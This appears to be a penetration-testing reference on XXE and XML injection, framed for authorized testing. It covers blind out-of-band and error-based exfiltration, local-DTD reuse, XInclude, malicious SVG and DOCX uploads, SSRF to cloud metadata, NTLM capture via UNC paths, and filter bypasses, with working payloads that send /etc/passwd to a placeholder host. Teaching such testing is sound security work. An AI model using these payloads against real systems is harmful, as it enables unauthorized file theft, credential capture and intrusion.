# XML Injection — XXE and Advanced Techniques

> Reference for **[XML Injection](../SKILL.md)**. Authorized testing only — read the [rules of engagement](../../../../CLAUDE.md) and the [shared methodology](../../../../references/methodology.md) first.

### Blind XXE

In many real-world cases the application does not reflect the value of an external entity back into the HTTP response, so the classic `/etc/passwd`-in-response example above does not directly apply. This is known as Blind XXE. The vulnerability is still present and still exploitable, but detection and data exfiltration require out-of-band (OOB) techniques or, when OOB traffic is blocked, an error-based technique.

#### Out-of-Band (OOB) Detection via Parameter Entities

Some parsers or WAF rules block classic general entities (`&xxe;`) but do not restrict parameter entities, which can only be referenced inside a DTD and are declared with a `%` instead of `&`. A tester can use a parameter entity to force the target server to make an outbound DNS/HTTP request to an attacker-controlled listener (e.g. Burp Collaborator, `interact.sh`, or a simple netcat/HTTP listener), confirming the injection is live even though nothing is reflected:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://<tester-controlled-host>/collect">
  %xxe;
]>
<foo>test</foo>
```

A resulting DNS lookup or HTTP hit on the listener confirms that the XML parser resolves external entities, i.e. the application is vulnerable, even with a fully blind response.

#### Out-of-Band Data Exfiltration via a Malicious External DTD

Once OOB interaction is confirmed, the tester can escalate from detection to actual file exfiltration by hosting a malicious external DTD on an attacker-controlled server and chaining parameter entities to smuggle file contents out inside a follow-up request.

Malicious DTD hosted at `http://<tester-controlled-host>/evil.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<tester-controlled-host>/?data=%file;'>">
%eval;
%exfil;
```

Payload sent to the target application:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://<tester-controlled-host>/evil.dtd">
  %xxe;
]>
<foo>test</foo>
```

When the target parses this document, it fetches `evil.dtd`, reads the local file into the `%file;` entity, and then makes a second outbound request embedding the file contents as a query parameter - which the tester captures on their listener. Because URLs cannot safely carry arbitrary binary/newline data, this technique is normally limited to single-line, URL-safe text; for binary files or files containing characters that break the URL, testers commonly combine this with a language-specific wrapper (e.g. PHP's `php://filter/convert.base64-encode/resource=`) to base64-encode the file content before exfiltration, where the target stack supports it.

#### Error-Based Exfiltration via a Remote External DTD

This variant still requires the target to make one outbound connection (to fetch the tester's DTD), but unlike the OOB technique above it does not require the attacker's server to receive a second request carrying the data - the file contents are leaked back through the application's own error response instead of a network callback. This is useful when outbound connections are allowed but the response body from the second exfiltration request would never reach the tester.

DTD hosted at `http://<tester-controlled-host>/error.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

Payload:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://<tester-controlled-host>/error.dtd">
  %xxe;
]>
<foo>test</foo>
```

The parser fetches the DTD, attempts to resolve a nonexistent path built from the concatenation of the target file's contents, fails, and - depending on the parser and how verbose the application's error handling is - throws an exception whose message discloses the attempted (and therefore now file-content-bearing) path. If the application returns raw parser errors in its response, this reveals the file contents directly.

#### Error-Based Exfiltration by Repurposing a Local DTD (Zero Outbound Connectivity)

The technique above still needs one outbound fetch. If the target environment truly has no outbound connectivity at all (fully egress-filtered), that is not an option either - and a fully internal DOCTYPE normally cannot redefine a parameter entity inside another parameter entity's definition (the XML spec permits this only within external DTDs, and most parsers enforce it).

A reliable workaround is to reference a DTD file that already exists on the target's own local filesystem as the "external" DTD (loaded via `file://` instead of `http://`), and then redefine one of the entities that DTD already declares. Because the reused DTD is technically still "external" from the parser's point of view (even though no network access occurs), the parameter-entity-redefinition trick becomes legal again, and the same error-based leak can be triggered with zero outbound connectivity.

This requires knowing the path of a DTD file that is actually present on the server. Common candidates worth probing for include XML-processing libraries bundled with the application server (application/servlet DTDs shipped inside JARs), and OS-level DTDs such as the GNOME/Yelp documentation DTD on many Linux systems (`/usr/share/yelp/dtd/docbookx.dtd`). A tester can enumerate candidates by submitting a payload that only loads the DTD (without redefining anything) - if the file doesn't exist, the parser throws a file-not-found error, so a wordlist of known DTD paths can be probed one at a time.

Example, assuming `/usr/local/app/schema.dtd` exists on the target and defines an entity called `custom_entity`:

```xml
<!DOCTYPE foo [
  <!ENTITY % local_dtd SYSTEM "file:///usr/local/app/schema.dtd">
  <!ENTITY % custom_entity '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
```

Note the redefined value of `custom_entity` is written using numeric character references (`&#x25;` for `%`, `&#x26;` for `&`, `&#x27;` for `'`) rather than the literal characters. This is necessary, not stylistic: the replacement text is itself parsed as DTD markup once substituted in, so a literal `%` or `&` inside it would be expanded immediately instead of surviving intact until the redefinition actually takes effect - the numeric references defer that expansion to the correct stage.

This loads the local DTD, overrides its `custom_entity` definition with the error-based exfiltration payload, and then invokes `%local_dtd;` so the parser processes the redefined entity - triggering the same file-content-in-error-message leak as above, but without a single byte of network traffic leaving the server. Tools such as the [dtd-finder](https://github.com/GoSecure/dtd-finder) project maintain lists of known DTD file paths (and can scan a filesystem or container image for DTDs actually present) to speed up this search.

### XInclude Attacks

Sometimes the tester only controls a single value that is later embedded into a larger, server-generated XML document (for example, a form field that ends up inside a back-end SOAP request). In that case the tester cannot control or inject a `<!DOCTYPE>` declaration, which rules out the classic entity-based attacks above. XInclude is a separate part of the XML specification that lets one XML document pull in content from another source, and it can be triggered from within an ordinary data value - no DOCTYPE required:

```txt
productId=<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>&storeId=1
```

If the back end embeds this value into its own XML document unescaped and its parser has XInclude processing enabled, the referenced file's contents are inlined at that point in the resulting document.

### XXE via File Upload

Many applications accept uploads of file formats that are XML-based or that contain embedded XML parts, even when the upload UI only advertises "documents" or "images." These are frequently overlooked as injection points because the tester is not interacting with an obvious XML API.

#### SVG

SVG is an XML-based image format. If an application accepts SVG uploads (or accepts arbitrary image formats and happens to process SVG), a crafted SVG file can carry a DOCTYPE with an external entity that is resolved during rendering/processing, and depending on the workflow, the resolved value may even be rendered visibly inside the generated image:

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

#### Office Open XML Documents (DOCX / XLSX / PPTX)

Modern office formats are ZIP archives containing multiple XML parts. A tester can unzip a legitimate sample file, inject a DOCTYPE/entity into one of the internal XML parts, and re-zip it, then upload it to any feature that parses or converts the document server-side (such as preview generation, text extraction, or format conversion).

Example: editing `word/document.xml` inside a `.docx`:

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<w:document>
  <w:body>
    <w:p><w:r><w:t>&xxe;</w:t></w:r></w:p>
  </w:body>
</w:document>
```

The same approach applies to `xl/workbook.xml` in `.xlsx` files and to the equivalent parts in `.pptx` files. This is a useful check for any endpoint that ingests office documents for indexing, thumbnailing, or conversion - such pipelines are often built on older or loosely-configured XML libraries even when the main application's own API layer has been hardened.

#### Other XML-Based Formats

Testers should also consider less obvious XML-based formats that an application might accept as input, including XLIFF (translation exchange files), RSS/Atom feeds, SOAP envelopes, and any custom import format documented as "XML" or "based on XML." Any of these can carry the same DOCTYPE/entity or XInclude payloads shown above.

### Escalating Impact: SSRF and Credential Capture

XXE is not limited to local file disclosure - the same external-entity mechanism is a request-forgery primitive, so testers should assess impact beyond `/etc/passwd`:

- SSRF to cloud metadata services: in cloud-hosted targets, pointing an entity at the instance metadata endpoint (e.g. `http://169.254.169.254/...` on AWS) can disclose temporary credentials - but note that AWS's current default, IMDSv2, requires a `PUT` request plus a custom header to obtain a session token before any `GET` will succeed, and XXE-driven SSRF (via a `SYSTEM` identifier) can typically only issue a plain `GET`. In practice this means a classic XXE->metadata credential grab now mostly only works against older or explicitly misconfigured instances that still have IMDSv1 enabled (`HttpTokens` not set to `required`) - check the instance's metadata options rather than assuming the endpoint is exploitable by default. Azure's and GCP's equivalent metadata endpoints similarly require specific headers (`Metadata: true` / `Metadata-Flavor: Google`) that a bare `SYSTEM "http://..."` entity cannot set, for the same reason. Even where direct credential theft is blocked, reaching the metadata endpoint at all is still useful for confirming SSRF and probing which cloud the target runs on.
- Internal network/port scanning: differences in response time or error messages between reachable and unreachable internal hosts/ports can be used to map internal network topology through the vulnerable server.
- Credential capture via UNC paths (Windows): on Windows-hosted parsers, pointing an entity at a UNC path (`file://///attacker-ip/share/x`) can cause the server to attempt SMB authentication to a tester-controlled listener, leaking the service account's NTLM hash for offline cracking.

These impacts should be reflected in how a finding's severity is scored, per the Test Objectives above - a blind, file-read-only XXE and an XXE that yields cloud credentials are very different findings even though the injection point is identical.

### Filter and WAF Bypass Techniques

If straightforward `<!DOCTYPE` payloads are being blocked or stripped, the following variations are worth trying before concluding the application is not vulnerable:

- Encoding the payload: some parsers accept alternative input encodings (e.g. UTF-7) that do not contain the literal byte sequences a filter is matching on, but are still decoded and parsed as XML by the underlying library before any filter logic runs. Re-encoding the entire payload can bypass naive signature-based filters that only look for plaintext `<!DOCTYPE` or `<!ENTITY`.
- Data URIs (`data:`): where the parser's protocol handling permits it, a base64-encoded payload can be smuggled in via a `data:text/plain;base64,...` parameter entity, keeping the actual DTD content out of the request in plaintext form.
- Alternate protocol wrappers instead of `file://`: on PHP-based stacks, wrappers such as `php://filter/convert.base64-encode/resource=` both bypass naive `file://`-string filters and solve the separate problem of exfiltrating binary/multi-line content (see the OOB exfiltration note above). On Java-based stacks, the `jar:` protocol can be used to reach files inside a ZIP/JAR archive, including one fetched from a remote URL, and is useful when direct `file://` access is blocked but archive-based access is not.
- Splitting the trust between two encodings: a small number of parsers will decode numeric HTML character references inside an entity value before re-parsing it as a DTD fragment; where this applies, expressing the blocked keywords as numeric character references can slip past a filter that only recognizes the literal string.

As always with filter bypasses, confirm the underlying parser/version actually exhibits the behavior being relied on rather than assuming any of the above works universally - these are leads to test, not guaranteed bypasses.

### A Note on Modern Parser Defaults

Many current XML parsing libraries and frameworks now ship with external entity resolution disabled by default, or provide a documented "secure processing" flag that testers should confirm is actually in use (this does not mean XXE testing can be skipped - see the [XML External Entity (XXE) Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)). In practice, exploitable XXE today is most often found where:

- A parser was configured securely for the application's primary API, but a secondary code path (file upload processing, document conversion, report generation, legacy SOAP endpoint) uses a different, unhardened parser instance.
- DTDs are disabled but XInclude processing was left enabled (these are typically separate configuration flags).
- A third-party library or dependency embeds its own XML parsing with insecure defaults.
- Older or custom-built parsers (embedded devices, legacy Java/C stacks) are still in use.

Testers should therefore test every XML-consuming code path independently rather than assuming that securing one API endpoint secures the whole application.
